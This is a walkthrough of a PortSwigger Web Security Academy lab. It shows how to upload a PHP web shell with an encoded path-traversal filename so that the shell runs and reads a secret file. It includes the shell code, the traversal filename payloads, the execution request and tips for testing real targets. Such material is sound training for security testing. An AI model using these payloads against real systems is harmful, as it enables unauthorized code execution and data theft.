# Web Shell Upload via Path Traversal

## Lab

**PortSwigger Web Security Academy — File Upload**

**Lab:** Web shell upload via path traversal

**Credentials:**

```text
Username: wiener
Password: peter
```

---

# 1. Objective

The application contains a vulnerable image upload functionality.

The goal is to:

1. Login as `wiener`.
    
2. Upload a PHP web shell.
    
3. Use Path Traversal to change the location where the file is stored.
    
4. Access the uploaded PHP file from its new location.
    
5. Use the web shell to read:
    

```text
/home/carlos/secret
```

6. Submit the returned secret to solve the lab.
    

---

# 2. Initial Observation

After logging in with:

```text
wiener:peter
```

I found an image upload functionality.

Normal uploaded images were stored under:

```text
/files/avatars/
```

For example:

```text
/files/avatars/img.jpg
```

---

# 3. Testing PHP Upload

I created a basic PHP web shell:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

and uploaded it as:

```text
shell.php
```

The application accepted the file.

However, accessing:

```http
GET /files/avatars/shell.php HTTP/2
```

did not execute the PHP code.

This indicated that the `/files/avatars/` directory does not execute PHP.

---

# 4. Testing Path Traversal

I then tested Path Traversal through the uploaded filename.

First, I tried:

```http
Content-Disposition: form-data; name="avatar"; filename="../shell.php"
```

The application responded:

```text
The file avatars/shell.php has been uploaded.
```

So the application normalized the traversal sequence:

```text
../
```

and the file remained inside:

```text
avatars/
```

---

# 5. Encoding the Traversal

I then encoded the traversal sequence.

Instead of:

```text
../shell.php
```

I used an encoded version of:

```text
../
```

The application accepted the filename and reported:

```text
The file avatars/../shell.php has been uploaded.
```

This was an important indicator.

Unlike the previous attempt, the server preserved:

```text
avatars/../
```

instead of normalizing it to:

```text
avatars/
```

---

# 6. Understanding the Path

The resulting path was effectively:

```text
/files/avatars/../shell.php
```

Path normalization gives:

```text
/files/avatars/../
        ↓
/files/
```

Therefore:

```text
/files/avatars/../shell.php
```

resolves to:

```text
/files/shell.php
```

The key point is that the file could be referenced outside the intended `avatars` directory.

---

# 7. Accessing the Web Shell

I requested:

```http
GET /files/avatars/../shell.php HTTP/2
```

The server returned Carlos's secret.

The PHP payload:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

was executed successfully.

I copied the returned secret and submitted it using the **Submit solution** button.

The lab was successfully solved.

---

# 8. Attack Chain

```text
Image Upload
      ↓
shell.php accepted
      ↓
PHP not executed inside /avatars/
      ↓
Try ../shell.php
      ↓
Application normalizes ../
      ↓
Use encoded traversal
      ↓
avatars/../shell.php accepted
      ↓
Path resolves outside avatars/
      ↓
PHP file becomes accessible
      ↓
PHP executes
      ↓
Read /home/carlos/secret
      ↓
Remote Code Execution
```

---

# 9. Core Vulnerability

The vulnerability is caused by **inconsistent path normalization**.

The application has an upload directory:

```text
/files/avatars/
```

but allows an attacker-controlled filename to contain a traversal sequence after encoding.

This creates a difference between:

```text
Upload validation / filename handling
```

and:

```text
Filesystem / URL path resolution
```

---

# 10. Why the First Attempt Failed

This request:

```http
filename="../shell.php"
```

resulted in:

```text
avatars/shell.php
```

The application normalized:

```text
../
```

before storing the file.

Therefore:

```text
../shell.php
```

did not escape the upload directory.

---

# 11. Why Encoding Worked

The encoded traversal survived the initial filename processing.

The server eventually produced a path equivalent to:

```text
/files/avatars/../shell.php
```

When the path was resolved:

```text
/files/avatars/../shell.php
             ↑
          go up one level
```

it became:

```text
/files/shell.php
```

This allowed the uploaded file to be referenced outside the intended upload directory.

---

# 12. Important Concept — Path Normalization

A path such as:

```text
/files/avatars/../shell.php
```

is logically equivalent to:

```text
/files/shell.php
```

because:

```text
avatars/
+
../
=
parent directory
```

The security issue occurs when one component validates the path before normalization while another component resolves it afterward.

---

# 13. What to Check in Real Bug Bounty Testing

When testing file uploads, investigate whether the filename is user-controlled:

```text
filename="..."
```

Then test how the application handles:

```text
../
..%2f
encoded separators
double encoding
path normalization
absolute paths
```

The important question is:

> **Can I influence the final filesystem path of the uploaded file?**

Also determine whether different directories have different execution behavior.

For example:

```text
/uploads/
    → static files

/files/
    → PHP execution
```

A path traversal vulnerability can become much more serious if it allows an attacker to place an executable file into a directory with server-side execution enabled.

---

# 14. Burp Workflow

```text
Browser
   ↓
Upload image
   ↓
Capture multipart request
   ↓
Modify filename
   ↓
../shell.php
   ↓
Observe normalization
   ↓
Encode traversal
   ↓
Upload succeeds
   ↓
Check resulting path
   ↓
Request uploaded file
   ↓
Verify PHP execution
   ↓
Prove impact
```

---

# 15. Important Observation

The most important progression was:

```text
shell.php
    ↓
Uploaded
    ↓
Not executed
```

then:

```text
../shell.php
    ↓
Normalized
    ↓
avatars/shell.php
```

then:

```text
Encoded ../
    ↓
avatars/../shell.php
    ↓
Traversal preserved
```

and finally:

```text
/files/avatars/../shell.php
    ↓
PHP execution
    ↓
Carlos's secret
```

This progression demonstrates how to turn an upload behavior into a working Path Traversal → RCE chain.

---

# 16. Lab Classification

```text
Category:
File Upload

Primary Vulnerability:
Path Traversal

Technique:
Encoded Path Traversal

Impact:
Remote Code Execution

Payload:
PHP Web Shell

Attack Chain:
File Upload → Path Traversal → PHP Execution → RCE
```

---

# 17. Related Files

This lab belongs primarily to:

```text
File-Upload-Path-Traversal.md
```

It should also be reviewed alongside:

```text
File-Upload-File-Execution.md
File-Upload-Validation-Bypass.md
```

because the final impact depends on the uploaded PHP file being executed.

---

# 18. Key Takeaways

- A successful upload does not necessarily mean the uploaded PHP file can execute.
    
- Always determine **where the uploaded file is stored**.
    
- Test whether the filename can influence the storage path.
    
- Test Path Traversal in the upload filename.
    
- Pay attention to **normalization differences**.
    
- Encoded traversal can sometimes bypass validation performed before decoding.
    
- A Path Traversal vulnerability becomes significantly more impactful when it allows an executable file to be placed or accessed in an executable context.
    
- Always verify the final impact instead of stopping at upload success.
    

---

# 19. One-Line Summary

> **An encoded Path Traversal in the uploaded filename bypassed the intended `avatars` storage directory, allowing the PHP web shell to be accessed through a path that resolved outside the directory and executed to disclose `/home/carlos/secret`.**